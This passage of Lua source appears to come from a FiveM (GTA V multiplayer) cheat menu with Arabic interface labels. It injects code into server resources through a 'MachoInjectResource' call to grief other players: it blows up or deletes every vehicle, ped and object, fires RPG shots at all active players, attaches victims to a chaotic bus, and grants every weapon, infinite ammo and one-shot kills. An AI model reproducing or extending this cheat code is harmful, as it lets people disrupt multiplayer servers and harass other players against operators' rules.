        while DoesEntityExist(bus) and DoesEntityExist(victim) and chaosCounter < maxChaos and busSpawnLoop do
            Citizen.Wait(math.random(1200, 2200))
            chaosCounter = chaosCounter + 1

            -- Re-request control
            if not NetworkHasControlOfEntity(bus) then NetworkRequestControlOfEntity(bus) end
            if not NetworkHasControlOfEntity(victim) then NetworkRequestControlOfEntity(victim) end

            -- Re-attach in new seat
            if IsEntityAttached(victim) then
                DetachEntity(victim, false, false)
                Citizen.Wait(math.random(100, 300))
            end

            if DoesEntityExist(bus) and DoesEntityExist(victim) then
                local newSpot = interiorSpots[math.random(#interiorSpots)]
                AttachEntityToEntity(victim, bus, 0, newSpot[1], newSpot[2], newSpot[3], 0.0, 0.0, 0.0, false, false, false, false, 2, true)

                -- Aggressive behaviors
                if chaosCounter % 3 == 0 then
                    SetEntityVelocity(bus, math.random(-15,15), math.random(-15,15), math.random(-3,8))
                end
                if chaosCounter % 2 == 0 then
                    StartVehicleHorn(bus, math.random(2000,5000), GetHashKey("HELDDOWN"), false)
                    SetVehicleLights(bus, 2)
                    SetVehicleIndicatorLights(bus, 0, true)
                    SetVehicleIndicatorLights(bus, 1, true)
                end
                if chaosCounter % 4 == 0 then
                    SetVehicleAlarm(bus, true)
                    SetVehicleAlarmTimeLeft(bus, 8000)
                end
                if chaosCounter % 3 == 0 then
                    for i = 0, 5 do
                        SetVehicleDoorOpen(bus, i, false, false)
                        Citizen.CreateThread(function()
                            Citizen.Wait(math.random(200,600))
                            if DoesEntityExist(bus) then SetVehicleDoorShut(bus, i, false) end
                        end)
                    end
                end
                if chaosCounter % 5 == 0 then
                    SetVehicleEngineOn(bus, true, true, false)
                end
                if chaosCounter % 6 == 0 then
                    SetVehicleSiren(bus, true)
                    Citizen.CreateThread(function()
                        Citizen.Wait(math.random(3000,6000))
                        if DoesEntityExist(bus) then SetVehicleSiren(bus, false) end
                    end)
                end
            end
        end

        -- Cleanup
        if DoesEntityExist(victim) and IsEntityAttached(victim) then
            DetachEntity(victim, true, true)
        end
        if DoesEntityExist(bus) then
            SetEntityAsMissionEntity(bus, false, false)
            SetEntityInvincible(bus, false)
            DeleteEntity(bus)
        end
    end)
end

-- Add menu integration
elseif id == 20108 then
    if item.checked then
        busSpawnLoop = true
        SendNotification("حلقة سبون الباصات", "تم التفعيل")
        StartBusSpawnLoop()
    else
        busSpawnLoop = false
        SendNotification("حلقة سبون الباصات", "تم الإيقاف")
    end
end

            elseif currentSection == 202 then
                if id == 20201 then
                    MachoInjectResource("any", [[
                        for _, veh in ipairs(GetGamePool("CVehicle")) do
                            AddExplosion(GetEntityCoords(veh), 2, 5.0, true, false, 1.0)
                            Citizen.Wait(50)
                        end
                    ]])
                elseif id == 20202 then
                    MachoInjectResource("any", [[
                        for _, veh in ipairs(GetGamePool("CVehicle")) do
                            if DoesEntityExist(veh) then
                                SetEntityAsMissionEntity(veh, true, true)
                                DeleteEntity(veh)
                            end
                        end
                    ]])
                elseif id == 20203 then
                    MachoInjectResource("any", [[
                        for _, ped in ipairs(GetGamePool("CPed")) do
                            if DoesEntityExist(ped) and not IsPedAPlayer(ped) then
                                DeleteEntity(ped)
                            end
                        end
                    ]])
                elseif id == 20204 then
                    MachoInjectResource("any", [[
                        for _, obj in ipairs(GetGamePool("CObject")) do
                            if DoesEntityExist(obj) then DeleteEntity(obj) end
                        end
                    ]])
                elseif id == 20205 then -- Kill Everyone
                    if item.checked then
                        killEveryoneEnabled = true
                        SendNotification("قتل الجميع", "تم التفعيل")
                        Citizen.CreateThread(function()
                            while killEveryoneEnabled do
                                Citizen.Wait(100)
                                local me = PlayerPedId()
                                local myCoords = GetEntityCoords(me)
                                for _, playerId in ipairs(GetActivePlayers()) do
                                    local ped = GetPlayerPed(playerId)
                                    if ped ~= me and DoesEntityExist(ped) then
                                        local coords = GetEntityCoords(ped)
                                        ShootSingleBuLLeTBetweenCoords(myCoords.x, myCoords.y, myCoords.z + 1.0, coords.x, coords.y, coords.z, 200.0, true, GetHashKey("WEAPON_RPG"), me, true, false, 100.0)
                                    end
                                end
                            end
                        end)
                    else
                        killEveryoneEnabled = false
                        SendNotification("قتل الجميع", "تم الإيقاف")
                    end
                elseif id == 20206 then -- Permanent Kill Everyone
                    if item.checked then
                        permKillEnabled = true
                        SendNotification("قتل الجميع الدائم", "تم التفعيل")
                        Citizen.CreateThread(function()
                            while permKillEnabled do
                                Citizen.Wait(100)
                                local me = PlayerPedId()
                                local myCoords = GetEntityCoords(me)
                                for _, playerId in ipairs(GetActivePlayers()) do
                                    local ped = GetPlayerPed(playerId)
                                    if ped ~= me and DoesEntityExist(ped) then
                                        local coords = GetEntityCoords(ped)
                                        ShootSingleBuLLeTBetweenCoords(myCoords.x, myCoords.y, myCoords.z + 1.0, coords.x, coords.y, coords.z, 300.0, true, GetHashKey("WEAPON_RPG"), me, true, false, 100.0)
                                    end
                                end
                            end
                        end)
                    else
                        permKillEnabled = false
                        SendNotification("قتل الجميع الدائم", "تم الإيقاف")
                    end
                elseif id == 20207 then -- No Clip (Press Q)
    if item.checked then
        noClipEnabled = true
        SendNotification("الطيران الحر", "اضغط Q للتبديل")
        MachoInjectResource("any", [[
            if noClipThread then
                noClipThread = nil
            end
            
            local noClipActive = false
            local running = true
            
            local function EnableNoClip()
                local getPlayerPed = PlayerPedId
                local getVehiclePedIsIn = GetVehiclePedIsIn
                local getEntityCoords = GetEntityCoords
                local getEntityHeading = GetEntityHeading
                local getGameplayCamRelativeHeading = GetGameplayCamRelativeHeading
                local getGameplayCamRelativePitch = GetGameplayCamRelativePitch
                local isDisabledControlJustPressed = IsDisabledControlJustPressed
                local isDisabledControlPressed = IsDisabledControlPressed
                local setEntityCoordsNoOffset = SetEntityCoordsNoOffset
                local setEntityHeading = SetEntityHeading

                noClipThread = CreateThread(function()
                    while running do
                        Citizen.Wait(0)

                        if isDisabledControlJustPressed(0, 44) then
                            noClipActive = not noClipActive
                        end

                        if noClipActive then
                            local speed = 2.0

                            local playerPed = getPlayerPed()
                            local vehicle = getVehiclePedIsIn(playerPed, false)
                            local inVehicle = vehicle ~= 0 and vehicle ~= nil
                            local entity = inVehicle and vehicle or playerPed

                            local position = getEntityCoords(entity, true)
                            local heading = getGameplayCamRelativeHeading() + getEntityHeading(entity)
                            local pitch = getGameplayCamRelativePitch()

                            local directionX = -math.sin(math.rad(heading))
                            local directionY = math.cos(math.rad(heading))
                            local directionZ = math.sin(math.rad(pitch))
                            local length = math.sqrt(directionX * directionX + directionY * directionY + directionZ * directionZ)

                            if length ~= 0 then
                                directionX, directionY, directionZ = directionX / length, directionY / length, directionZ / length
                            end

                            if isDisabledControlPressed(0, 21) then speed = speed + 2.5 end
                            if isDisabledControlPressed(0, 19) then speed = 0.25 end

                            if isDisabledControlPressed(0, 32) then
                                position = position + vector3(directionX, directionY, directionZ) * speed
                            end
                            if isDisabledControlPressed(0, 34) then
                                position = position + vector3(-directionY, directionX, 0.0) * speed
                            end
                            if isDisabledControlPressed(0, 269) then
                                position = position - vector3(directionX, directionY, directionZ) * speed
                            end
                            if isDisabledControlPressed(0, 9) then
                                position = position + vector3(directionY, -directionX, 0.0) * speed
                            end
                            if isDisabledControlPressed(0, 22) then
                                position = position + vector3(0.0, 0.0, speed)
                            end
                            if isDisabledControlPressed(0, 36) then
                                position = position - vector3(0.0, 0.0, speed)
                            end

                            setEntityCoordsNoOffset(entity, position.x, position.y, position.z, true, true, true)
                            setEntityHeading(entity, heading)
                        end
                    end
                end)
            end
            EnableNoClip()
        ]])
    else
        noClipEnabled = false
        SendNotification("الطيران الحر", "تم الإيقاف")  
        MachoInjectResource("any", [[
            if noClipThread then
                running = false
                noClipActive = false
                noClipThread = nil
            end
        ]])
    end
                elseif id == 20208 then -- Free Camera (H)
                    if item.checked then
                        freeCameraFeatureEnabled = true
                        SendNotification("الكاميرا الحرة", "اضغط H للتبديل")
                        MachoInjectResource("any", [[
                            freeCameraFeatureEnabled = true

                            local function initializeFreecam()
                                local isFreecamActive = false
                                local freecamHandle = nil
                                local targetCoords, targetEntity = nil, nil
                                local currentFeatureIndex = 1

                                local pedsToSpawn = { "s_m_m_movalien_01", "u_m_y_zombie_01", "s_m_y_blackops_01", "csb_abigail", "a_c_coyote" }
                                local currentPedIndex = 1

                                local stopFreecam, startFreecam

                                local Features = {
                                    "Look-Around",
                                    "Spawn Ped",
                                    "Teleport",
                                    "Delete Entity",
                                    "Fling Entity",
                                    "Flip Vehicle",
                                    "Launch Vehicle",
                                    "Teleport Vehicle",
                                    "Mess With Vehicle"
                                }

                                local function drawText(content, x, y, options)
                                    SetTextFont(options.font or 4)
                                    SetTextScale(0.0, options.scale or 0.3)
                                    SetTextColour(options.color[1], options.color[2], options.color[3], options.color[4])
                                    SetTextOutline()
                                    if options.shadow then SetTextDropShadow(2, 0, 0, 0, 255) end
                                    SetTextCentre(true)
                                    BeginTextCommandDisplayText("STRING")
                                    AddTextComponentSubstringPlayerName(content)
                                    EndTextCommandDisplayText(x, y)
                                end

                                local function drawThread()
                                    while isFreecamActive do
                                        Citizen.Wait(0)
                                        drawText("•", 0.5, 0.485, {font = 4, scale = 0.5, color = {255,255,255,200}})

                                        local ui = { x = 0.5, y = 0.75, lineHeight = 0.03, maxVisible = 7, colors = { text = {245, 245, 245, 120}, selected = {52, 152, 219, 255} } }
                                        local numFeatures = #Features
                                        local startIdx, endIdx = 1, numFeatures
                                        if numFeatures > ui.maxVisible then
                                            startIdx = math.max(1, currentFeatureIndex - math.floor(ui.maxVisible / 2))
                                            endIdx = math.min(numFeatures, startIdx + ui.maxVisible - 1)
                                            if endIdx == numFeatures then
                                                startIdx = numFeatures - ui.maxVisible + 1
                                            end
                                        end

                                        drawText(("%d/%d"):format(currentFeatureIndex, numFeatures), ui.x, ui.y - 0.035, {scale = 0.25, color = {255,255,255,120}})

                                        local displayCount = 0
                                        for i = startIdx, endIdx do
                                            local featureName = Features[i]
                                            local isSelected = (i == currentFeatureIndex)
                                            local lineY = ui.y + (displayCount * ui.lineHeight)
                                            if isSelected then
                                                drawText(("[ %s ]"):format(featureName), ui.x, lineY, {scale = 0.32, color = ui.colors.selected, shadow = true})
                                            else
                                                drawText(featureName, ui.x, lineY, {scale = 0.28, color = ui.colors.text})
                                            end
                                            displayCount = displayCount + 1
                                        end
                                    end
                                end

                                local function logicThread()
                                    while isFreecamActive do
                                        Citizen.Wait(0)
                                        if IsDisabledControlJustPressed(0, 241) then 
                                            currentFeatureIndex = (currentFeatureIndex - 2 + #Features) % #Features + 1 
                                        elseif IsDisabledControlJustPressed(0, 242) then 
                                            currentFeatureIndex = (currentFeatureIndex % #Features) + 1 
                                        end

                                        if IsDisabledControlJustPressed(0, 24) then
                                            local currentFeature = Features[currentFeatureIndex]
                                            
                                            if currentFeature == "Teleport" and targetCoords then
                                                local playerPed = PlayerPedId()
                                                local _, groundZ = GetGroundZFor_3dCoord(targetCoords.x, targetCoords.y, targetCoords.z + 1.0, false)
                                                SetEntityCoords(playerPed, targetCoords.x, targetCoords.y, groundZ and groundZ + 1.0 or targetCoords.z, false, false, false, true)
                                            
                                            elseif currentFeature == "Spawn Ped" and targetCoords then
                                                local model = pedsToSpawn[currentPedIndex]
                                                Citizen.CreateThread(function()
                                                    local modelHash = GetHashKey(model)
                                                    RequestModel(modelHash)
                                                    local timeout = 2000
                                                    while not HasModelLoaded(modelHash) and timeout > 0 do
                                                        Citizen.Wait(100)
                                                        timeout = timeout - 100
                                                    end
                                                    if HasModelLoaded(modelHash) then
                                                        local _, groundZ = GetGroundZFor_3dCoord(targetCoords.x, targetCoords.y, targetCoords.z, false)
                                                        local spawnPos = vector3(targetCoords.x, targetCoords.y, groundZ and groundZ + 1.0 or targetCoords.z)
                                                        local newPed = CreatePed(4, modelHash, spawnPos.x, spawnPos.y, spawnPos.z, 0.0, true, true)
                                                        SetModelAsNoLongerNeeded(modelHash)
                                                        TaskStandStill(newPed, -1)
                                                        currentPedIndex = (currentPedIndex % #pedsToSpawn) + 1
                                                    end
                                                end)
                                            
                                            elseif currentFeature == "Delete Entity" and targetEntity and DoesEntityExist(targetEntity) then
                                                SetEntityAsMissionEntity(targetEntity, true, true)
                                                DeleteEntity(targetEntity)
                                            
                                            elseif currentFeature == "Fling Entity" and targetEntity and (IsEntityAPed(targetEntity) or IsEntityAVehicle(targetEntity)) then
                                                ApplyForceToEntity(targetEntity, 1, math.random(-50.0, 50.0), math.random(-50.0, 50.0), 50.0, 0.0, 0.0, 0.0, 0, true, true, true, false, true)
                                            
                                            elseif currentFeature == "Flip Vehicle" and targetEntity and IsEntityAVehicle(targetEntity) then
                                                SetVehicleOnGroundProperly(targetEntity)
                                            
                                            elseif currentFeature == "Launch Vehicle" and targetEntity and IsEntityAVehicle(targetEntity) then
                                                ApplyForceToEntity(targetEntity, 1, 0.0, 0.0, 100.0, 0.0, 0.0, 0.0, 0, true, true, true, false, true)
                                            
                                            elseif currentFeature == "Teleport Vehicle" and targetEntity and IsEntityAVehicle(targetEntity) then
                                                local currentCoords = GetEntityCoords(targetEntity)
                                                local newCoords = currentCoords + GetEntityForwardVector(targetEntity) * 5.0 + vector3(0.0, 0.0, 50.0)
                                                SetEntityCoords(targetEntity, newCoords.x, newCoords.y, newCoords.z, false, false, false, true)
                                            
                                            elseif currentFeature == "Mess With Vehicle" and targetEntity and IsEntityAVehicle(targetEntity) then
                                                local actions = {
                                                    function(veh) SetVehicleTyreBurst(veh, math.random(0, 5), false, 1000.0) end,
                                                    function(veh) SetVehicleDoorOpen(veh, math.random(0, 5), false, false) end,
                                                    function(veh) SetVehicleEngineOn(veh, not IsVehicleEngineOn(veh), false, true) end,
                                                    function(veh) SetVehicleLights(veh, math.random(0, 2)) end,
                                                    function(veh) StartVehicleHorn(veh, 1000, "HELDDOWN", false) end
                                                }
                                                local randomAction = actions[math.random(#actions)]
                                                randomAction(targetEntity)
                                            end
                                        end
                                    end
                                end

                                local function cameraThread()
                                    local baseSpeed, boostSpeed, slowSpeed = 1.0, 9.0, 0.1
                                    local mouseSensitivity = 7.5
                                    
                                    local function clamp(val, min, max) 
                                        return math.max(min, math.min(max, val)) 
                                    end
                                    
                                    local function rotToDir(rot) 
                                        local radX, radZ = math.rad(rot.x), math.rad(rot.z)
                                        return vector3(-math.sin(radZ)*math.cos(radX), math.cos(radZ)*math.cos(radX), math.sin(radX))
                                    end

                                    while isFreecamActive do
                                        Citizen.Wait(0)
                                        local camPos, camRotRaw = GetCamCoord(freecamHandle), GetCamRot(freecamHandle, 2)
                                        local camRot = { x = camRotRaw.x, y = camRotRaw.y, z = camRotRaw.z }
                                        local direction = rotToDir(camRot)
                                        local right = vector3(direction.y, -direction.x, 0)

                                        local speed = baseSpeed
                                        if IsDisabledControlPressed(0, 21) then speed = boostSpeed end
                                        if IsDisabledControlPressed(0, 19) then speed = slowSpeed end

                                        if IsDisabledControlPressed(0, 32) then camPos = camPos + direction * speed end
                                        if IsDisabledControlPressed(0, 33) then camPos = camPos - direction * speed end
                                        if IsDisabledControlPressed(0, 34) then camPos = camPos - right * speed end
                                        if IsDisabledControlPressed(0, 35) then camPos = camPos + right * speed end
                                        if IsDisabledControlPressed(0, 22) then camPos = camPos + vector3(0, 0, 1.0) * speed end
                                        if IsDisabledControlPressed(0, 36) then camPos = camPos - vector3(0, 0, 1.0) * speed end

                                        local mouseX, mouseY = GetControlNormal(0,1)*mouseSensitivity, GetControlNormal(0,2)*mouseSensitivity
                                        camRot.x = clamp(camRot.x-mouseY, -89.0, 89.0)
                                        camRot.z = camRot.z-mouseX

                                        SetCamCoord(freecamHandle, camPos.x, camPos.y, camPos.z)
                                        SetCamRot(freecamHandle, camRot.x, camRot.y, camRot.z, 2)
                                        SetFocusPosAndVel(camPos.x, camPos.y, camPos.z, 0.0, 0.0, 0.0)

                                        local ray = StartShapeTestRay(camPos.x, camPos.y, camPos.z, camPos.x+direction.x*1000.0, camPos.y+direction.y*1000.0, camPos.z+direction.z*1000.0, -1, PlayerPedId(), 7)
                                        local _, hit, coords, _, entity = GetShapeTestResult(ray)
                                        if hit then 
                                            targetCoords, targetEntity = coords, entity 
                                        else 
                                            targetCoords, targetEntity = nil, nil 
                                        end
                                    end
                                end

                                startFreecam = function()
                                    if isFreecamActive then return end
                                    isFreecamActive = true
                                    local startPos, startRot, startFov = GetGameplayCamCoord(), GetGameplayCamRot(2), GetGameplayCamFov()
                                    freecamHandle = CreateCamWithParams("DEFAULT_SCRIPTED_CAMERA", startPos.x, startPos.y, startPos.z, startRot.x, startRot.y, startRot.z, startFov, true, 2)

                                    if not DoesCamExist(freecamHandle) then 
                                        isFreecamActive = false
                                        return 
                                    end

                                    RenderScriptCams(true, false, 0, true, true)
                                    SetCamActive(freecamHandle, true)
                                    Citizen.CreateThread(drawThread)
                                    Citizen.CreateThread(logicThread)
                                    Citizen.CreateThread(cameraThread)
                                end

                                stopFreecam = function()
                                    if not isFreecamActive then return end
                                    isFreecamActive = false
                                    if freecamHandle and DoesCamExist(freecamHandle) then 
                                        SetCamActive(freecamHandle, false)
                                        RenderScriptCams(false, false, 0, true, true)
                                        DestroyCam(freecamHandle, false)
                                    end
                                    Citizen.Wait(10)
                                    SetFocusEntity(PlayerPedId())
                                    ClearFocus()
                                    freecamHandle = nil
                                end

                                Citizen.CreateThread(function()
                                    while freeCameraFeatureEnabled do 
                                        Citizen.Wait(0)
                                        if IsDisabledControlJustPressed(0, 74) then
                                            if isFreecamActive then 
                                                stopFreecam()
                                            else 
                                                startFreecam() 
                                            end
                                        end
                                    end
                                end)
                            end

                            initializeFreecam()
                        ]])
                    else
                        freeCameraFeatureEnabled = false
                        SendNotification("الكاميرا الحرة", "تم الإيقاف")
                        MachoInjectResource("any", [[
                            -- No need to stop, thread will exit naturally due to freeCameraFeatureEnabled = false
                        ]])
                    end
   elseif id == 20209 then -- Ride Player
    if item.checked then
        rideEnabled = true
        SendNotification("ركوب اللاعب", "اضغط E للتحكم: 1-ركوب، 2-إيقاف، 3-إعادة تشغيل")
        Citizen.CreateThread(function()
            local rideState = 0 -- 0 = متوقف، 1 = مركب، 2 = إيقاف مؤقت
            local playerPed = PlayerPedId()
            local attachedTo = nil
            local ridingThread = nil
            
            local function startRiding()
                rideState = 1
                riding = true
                SetEntityInvincible(playerPed, true)
                SendNotification("ركوب اللاعب", "تم الركوب على أقرب لاعب! سيتم التكرار تلقائيًا")
                
                ridingThread = Citizen.CreateThread(function()
                    while rideState == 1 and rideEnabled do
                        Citizen.Wait(1000)
                        
                        -- فحص إذا كان اللاعب لا يزال في حالة ركوب
                        if rideState ~= 1 then
                            break
                        end
                        
                        if not IsEntityAttached(playerPed) then
                            local coords = GetEntityCoords(playerPed)
                            local closestPed = nil
                            local closestDistance = 15.0
                            
                            for _, playerId in ipairs(GetActivePlayers()) do
                                local ped = GetPlayerPed(playerId)
                                if ped ~= playerPed and DoesEntityExist(ped) then
                                    local pedCoords = GetEntityCoords(ped)
                                    local distance = #(coords - pedCoords)
                                    if distance < closestDistance then
                                        closestPed = ped
                                        closestDistance = distance
                                    end
                                end
                            end
                            
                            if closestPed and rideState == 1 then
                                attachedTo = closestPed
                                NetworkRequestControlOfEntity(closestPed)
                                AttachEntityToEntity(playerPed, closestPed, 0, 0.0, 0.0, 1.0, 0.0, 0.0, 0.0, false, false, false, false, 2, true)
                            end
                        end
                    end
                end)
            end
             
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
            local function stopRiding()
                rideState = 2 -- تغيير إلى حالة إيقاف مؤقت بدلاً من 0
                riding = false
                
                -- الانتظار قليلاً قبل فصل اللاعب لإيقاف Thread
                Citizen.Wait(100)
                
                if IsEntityAttached(playerPed) then
                    DetachEntity(playerPed, true, true)
                end
                SetEntityInvincible(playerPed, false)
                attachedTo = nil
                SendNotification("ركوب اللاعب", "تم إيقاف الركوب مؤقتاً")
            end
            
            local function fullStop()
                rideState = 0
                riding = false
                
                if IsEntityAttached(playerPed) then
                    DetachEntity(playerPed, true, true)
                end
                SetEntityInvincible(playerPed, false)
                attachedTo = nil
            end
            
            -- انتظار ضغط المفتاح
            while rideEnabled do
                Citizen.Wait(0)
                
                if IsControlJustPressed(0, 38) then -- E key
                    if rideState == 0 then
                        -- بدء الركوب
                        startRiding()
                    elseif rideState == 1 then
                        -- إيقاف مؤقت
                        stopRiding()
                    elseif rideState == 2 then
                        -- إعادة الركوب
                        startRiding()
                    end
                end
            end
            
            -- تنظيف عند إيقاف النظام
            fullStop()
        end)
    else
        -- إلغاء checkbox
        rideEnabled = false
        local playerPed = PlayerPedId()
        
        if IsEntityAttached(playerPed) then
            DetachEntity(playerPed, true, true)
        end
        SetEntityInvincible(playerPed, false)
        riding = false
        attachedTo = nil
        SendNotification("ركوب اللاعب", "تم إيقاف النظام")
    end
end
end
end


        if tab.name == "الاسلحه" then
    if currentSection == 301 then
        if id == 30101 then
            if item.checked then
                MachoInjectResource("any", [[
                    infiniteAmmoEnabled = true
                    CreateThread(function()
                        while infiniteAmmoEnabled do
                            SetPedInfiniteAmmoClip(PlayerPedId(), true)
                            Wait(0)
                        end
                    end)
                ]])
                SendNotification("الأسلحة", "تم تفعيل الذخيرة اللانهائية")
            else
                MachoInjectResource("any", [[infiniteAmmoEnabled = false SetPedInfiniteAmmoClip(PlayerPedId(), false)]])
                SendNotification("الأسلحة", "تم إيقاف الذخيرة اللانهائية")
            end
        elseif id == 30104 then
            if item.checked then
                MachoInjectResource("any", [[
                    oneShotKillEnabled = true
                    CreateThread(function()
                        while oneShotKillEnabled do
                            local weapon = GetSelectedPedWeapon(PlayerPedId())
                            if weapon ~= 0 then SetWeaponDamageModifier(weapon, 1000.0) end
                            Wait(0)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[oneShotKillEnabled = false SetWeaponDamageModifier(GetSelectedPedWeapon(PlayerPedId()), 1.0)]])
            end
        elseif id == 30105 then
            if item.checked then
                MachoInjectResource("any", [[
                    rapidFireEnabled = true
                    CreateThread(function()
                        while rapidFireEnabled do
                            if IsPedShooting(PlayerPedId()) then
                                SetPlayerWeaponDamageModifier(PlayerId(), 10.0)
                            end
                            Wait(0)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[rapidFireEnabled = false]])
            end
        elseif id == 30106 then
            if item.checked then
                MachoInjectResource("any", [[
                    noRecoilEnabled = true
                    CreateThread(function()
                        while noRecoilEnabled do
                            if IsPedShooting(PlayerPedId()) then
                                ShakeGameplayCam("SMALL_EXPLOSION_SHAKE", 0.0)
                            end
                            Wait(0)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[noRecoilEnabled = false]])
            end
        end
    elseif currentSection == 302 then
        if id == 30201 then
            if item.checked then
                MachoInjectResource("any", [[SetWeaponAccuracyModifier(PlayerId(), 999.0)]])
            else
                MachoInjectResource("any", [[SetWeaponAccuracyModifier(PlayerId(), 1.0)]])
            end
        elseif id == 30202 then
            if item.checked then
                MachoInjectResource("any", [[
                    fastReloadEnabled = true
                    CreateThread(function()
                        while fastReloadEnabled do
                            SetPedReloadTimeMultiplier(PlayerPedId(), 0.1)
                            Wait(0)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[fastReloadEnabled = false]])
            end
        elseif id == 30203 then
            if item.checked then
                MachoInjectResource("any", [[
                    infiniteRangeEnabled = true
                    CreateThread(function()
                        while infiniteRangeEnabled do
                            SetWeaponRangeMultiplier(PlayerId(), 9999.0)
                            Wait(1000)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[infiniteRangeEnabled = false]])
            end
        elseif id == 30204 then
            if item.checked then
                MachoInjectResource("any", [[
                    rainbowGunEnabled = true
                    CreateThread(function()
                        while rainbowGunEnabled do
                            local weapon = GetCurrentPedWeaponEntityIndex(PlayerPedId())
                            if weapon and weapon ~= 0 then
                                SetEntityCustomPrimaryColour(weapon, math.random(0,255), math.random(0,255), math.random(0,255))
                            end
                            Wait(100)
                        end
                    end)
                ]])
            else
                MachoInjectResource("any", [[rainbowGunEnabled = false]])
            end
        elseif id == 30205 then
            if item.checked then
                MachoInjectResource("any", [[SetEntityVisible(GetCurrentPedWeaponEntityIndex(PlayerPedId()), false)]])
            else
                MachoInjectResource("any", [[SetEntityVisible(GetCurrentPedWeaponEntityIndex(PlayerPedId()), true)]])
            end
        elseif id == 30206 then
            if item.checked then
                MachoInjectResource("any", [[SetFlashLightKeepOnWhileMoving(true) SetWeaponEffectStrengthMultiplier(0.0)]])
            else
                MachoInjectResource("any", [[SetWeaponEffectStrengthMultiplier(1.0)]])
            end
        end
            elseif currentSection == 303 then
                if id == 30301 then
                    MachoInjectResource("vrp", [[
                        if tvRP and tvRP.giveWeapons then
                            tvRP.giveWeapons({
                                ["WEAPON_PISTOL"] = {ammo = 999},
                                ["WEAPON_COMBATPISTOL"] = {ammo = 999},
                                ["WEAPON_APPISTOL"] = {ammo = 999},
                                ["WEAPON_PISTOL50"] = {ammo = 999},
                                ["WEAPON_REVOLVER"] = {ammo = 999},
                                ["WEAPON_SMG"] = {ammo = 999},
                                ["WEAPON_MICROSMG"] = {ammo = 999},
                                ["WEAPON_ASSAULTRIFLE"] = {ammo = 999},
                                ["WEAPON_CARBINERIFLE"] = {ammo = 999},
                                ["WEAPON_SPECIALCARBINE"] = {ammo = 999},
                                ["WEAPON_PUMPSHOTGUN"] = {ammo = 999},
                                ["WEAPON_SNIPERRIFLE"] = {ammo = 999},
                                ["WEAPON_HEAVYSNIPER"] = {ammo = 999},
                                ["WEAPON_MINIGUN"] = {ammo = 999},
                                ["WEAPON_RPG"] = {ammo = 999},
                                ["WEAPON_GRENADELAUNCHER"] = {ammo = 999},
                                ["WEAPON_FIREWORK"] = {ammo = 999},
                                ["WEAPON_HOMINGLAUNCHER"] = {ammo = 999},
                                ["WEAPON_BAT"] = {ammo = 999},
                                ["WEAPON_KNIFE"] = {ammo = 999}
                            }, true)
                        end
                    ]])
                    SendNotification("الأسلحة", "تم إعطاء جميع أسلحة VRP")
                elseif id == 30302 then
                    MachoInjectResource("any", [[
                        local ped = PlayerPedId()
                        local weapons = {
                            "WEAPON_KNIFE", "WEAPON_BAT", "WEAPON_PISTOL", "WEAPON_COMBATPISTOL",
                            "WEAPON_APPISTOL", "WEAPON_PISTOL50", "WEAPON_REVOLVER",
                            "WEAPON_SNSPISTOL", "WEAPON_HEAVYPISTOL",
                            "WEAPON_MICROSMG", "WEAPON_SMG", "WEAPON_ASSAULTSMG",
                            "WEAPON_MINISMG", "WEAPON_COMBATPDW",
                            "WEAPON_ASSAULTRIFLE", "WEAPON_CARBINERIFLE", "WEAPON_ADVANCEDRIFLE",
                            "WEAPON_SPECIALCARBINE", "WEAPON_BULLPUPRIFLE",
                            "WEAPON_PUMPSHOTGUN", "WEAPON_SAWNOFFSHOTGUN", "WEAPON_BULLPUPSHOTGUN",
                            "WEAPON_HEAVYSHOTGUN", "WEAPON_SNIPERRIFLE", "WEAPON_HEAVYSNIPER",
                            "WEAPON_MARKSMANRIFLE", "WEAPON_GRENADELAUNCHER", "WEAPON_RPG",
                            "WEAPON_MINIGUN", "WEAPON_FIREWORK", "WEAPON_HOMINGLAUNCHER"
                        }
                        for _, weapon in ipairs(weapons) do
                            GiveWeaponToPed(ped, GetHashKey(weapon), 999, false, true)
                        end
                        SetPedInfiniteAmmoClip(ped, true)
                    ]])
                   SendNotification("الأسلحة", "تم إعطاء جميع أسلحة Eagle")
                elseif id == 30303 then
                    MachoInjectResource("any", [[RemoveAllPedWeapons(PlayerPedId(), true)]])
                    SendNotification("الأسلحة", "تم إزالة جميع الأسلحة")
                elseif id == 30304 then
                    MachoInjectResource("any", [[
                        local ped = PlayerPedId()
                        local weapon = GetSelectedPedWeapon(ped)
                        GiveWeaponComponentToPed(ped, weapon, GetHashKey("COMPONENT_AT_AR_SUPP"))
                        GiveWeaponComponentToPed(ped, weapon, GetHashKey("COMPONENT_AT_AR_AFGRIP"))
                        GiveWeaponComponentToPed(ped, weapon, GetHashKey("COMPONENT_AT_SCOPE_MACRO"))
                    ]])
                    SendNotification("الأسلحة", "تم إضافة الإضافات للأسلحة")
                elseif id == 30305 then
                    MachoInjectResource("any", [[SetPedDropsWeapon(PlayerPedId())]])
                    SendNotification("الأسلحة", "تم رمي السلاح")
                elseif id == 30306 then
                    MachoInjectResource("any", [[WashDecalsFromVehicle(GetCurrentPedWeaponEntityIndex(PlayerPedId()), 1.0)]])
                    SendNotification("الأسلحة", "تم تنظيف السلاح")
                end
            end
        end

        if tab.name == "السيرفر" then
            if currentSection == 100 then
                if id == -2 then -- Select Everyone
                    for i, itm in ipairs(tab.sections[100]) do
                        if itm.type == "checkbox" then
                            itm.checked = true
                            selectedPlayers[itm.id] = true
                        end
                    end
                    SendCurrentMenu()
                    SendNotification("التحديد", "تم تحديد جميع اللاعبين")
                elseif id == -3 then -- Deselect Everyone
                    for i, itm in ipairs(tab.sections[100]) do
                        if itm.type == "checkbox" then
                            itm.checked = false
                            selectedPlayers[itm.id] = false
                        end
                    end
                    SendCurrentMenu()
                    SendNotification("التحديد", "تم إلغاء تحديد جميع اللاعبين")
                elseif id == -4 then -- Refresh List
                    refreshPlayerList()
                    SendCurrentMenu()
                    SendNotification("التحديد", "تم تحديث السيرفر")
                end
            elseif currentSection == 201 then
                if id == 1 then -- Attach ALL Vehicles
